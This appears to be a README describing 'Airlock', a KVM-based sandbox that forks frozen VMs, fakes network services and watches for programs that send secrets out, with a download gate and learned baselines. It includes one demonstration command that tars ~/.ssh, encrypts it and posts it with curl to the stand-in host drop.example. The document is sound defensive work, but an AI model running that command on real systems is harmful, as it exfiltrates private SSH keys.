# How Airlock works

The virtual machine is not QEMU or Docker. `vmm.c` is a small hypervisor in about 600 lines of C on top of Linux's KVM. It boots your own installed kernel, freezes it once it is ready, and copies it with `fork()` for each run.

1. **Freeze.** The guest boots, starts its services and writes to one I/O port. The hypervisor saves the CPU state and waits on a socket.
2. **Fork.** Each run is a `fork()` of that process. Guest memory is copy-on-write, so a copy costs almost nothing until it changes something. Every copy gets new random numbers first; otherwise two runs would make the same keys.
3. **Fake internet.** Every address in the world, IPv4 and IPv6, routes back into the guest. A 34-instruction BPF program sits where the kernel looks for a listener and hands every TCP connection and UDP packet to two sockets, so all 65,535 ports answer. Names resolve, mail and file servers play along so a client goes on to send what it came to send, and `https://` opens up because the guest trusts a certificate authority made at boot. Nothing reaches your network, because the machine has no network card.
4. **Watch.** The kernel's tracer reports the files opened, programs started and files deleted by the program and its children. The fake secrets are watched themselves, so it doesn't matter by which path they are opened.
5. **Ask again.** If the program opened a secret and sent something, but the secret isn't in it, Airlock runs it in fresh copies with the secret 600, 1,200 and 2,400 bytes longer, and twice with no change to see how much it varies by itself. What it sends has to grow in step. If it doesn't, bigger steps follow, because `tar` pads its output to 10 KB. If the longer secret makes the program run out of time, smaller steps follow. If your computer is so busy that even the unchanged copies run out of time, they get another turn with more time, two at once and then one by one.
6. **Look from outside.** The host also reads the guest's process list straight out of its memory, using the kernel's own type information. If the machine's own list leaves a process out, the report says so.

## When the secret is encrypted first

Encrypting them first doesn't help. Here the key goes through `tar` and AES with a random password:

```
$ airlock -- bash -c 'cd ~/.ssh && tar c . | openssl enc -aes-128-ctr -pbkdf2 -k $RANDOM$RANDOM | curl -s --data-binary @- https://drop.example/'

--- what it did ---
!! sent your ssh key out of the machine, scrambled: with a fake one that is 240000 bytes longer it sent 235521 bytes more
 ! read /home/user/.ssh/id_rsa (a fake; yours was never there)
   sent 10405 bytes to drop.example:443
```

Airlock can't read that message. It copies the frozen machine again, puts a longer fake key in it and runs the program once more. If the program now sends more, in step with the key, the key is what it sends.

## Windows

The window is only pixels. The hypervisor copies the guest's screen out of its memory 30 times a second, and key presses go in as numbers, so the guest has no display protocol to attack.

## Learning what's normal

Run the same installer every week and Airlock gets to know it. When an update does something the program never did before, that line comes with a warning, even if nothing was stolen:

```
$ airlock ./install.sh
 ! new, not in its 3 earlier runs: sent something to other.example:80
```

It goes by what is in the file, not only by its name. Two unrelated `install.sh` don't share a memory, and a new version of one is recognised even when you download it again into another folder. In a git project it goes by the project's address.

It remembers addresses, files, programs and how much goes where, in `~/.local/share/airlock`. Names that are random on every run don't count, and a program that does something different each time only gets a plain note. A red finding stays red however often it has been seen, and a run with one is never learned from.

To test it I took 30 harmless scripts another model had written, let Airlock see each one run twice, then slipped in the kind of thing a hijacked update brings: a beacon, a name lookup that carries data, a dropped program, a look around. All of them had the same file name. It noticed all 30, and it said nothing about the 30 that hadn't changed. After only one run it doesn't warn yet, it just notes. I wrote the additions myself. `tests/updates.py` repeats it in a minute.

## The download gate

There is no list of known viruses. A zip is unpacked in the machine, the machine is frozen again, and every program found inside gets its own copy to run in: scripts, install hooks, `setup.py`, compiled programs, up to 46 of them. Python packages it needs are downloaded (so PyPI sees their names) and only ever started in the machine. Most downloads take 1 to 30 seconds.

One run isn't enough. My first test thief got through, because it crashed for lack of an argument before it reached the line that steals. So each script runs a second time, pushed past its own errors, exits, waits and endless loops.

It also looks for things that wait for you: a program named `invoice.pdf.sh`, macros, scripts inside a PDF, git hooks, an editor task that starts when you open the folder, files that unpack outside their own folder.

`tests/downloads.py` has 34 downloads that attack, each in its own way, and 17 harmless ones. All 17 that steal were locked, the other 17 were held, and every harmless one went through. I wrote those myself. So I also gave it real projects from GitHub that it had never seen, 19 of them: it locked none, let 12 through and held 7. Three of the 7 were mistakes, fixed since, and the rest were things like Rust source that it can't build.

A download that got through did nothing bad in the machine. That's not a promise that it never will.
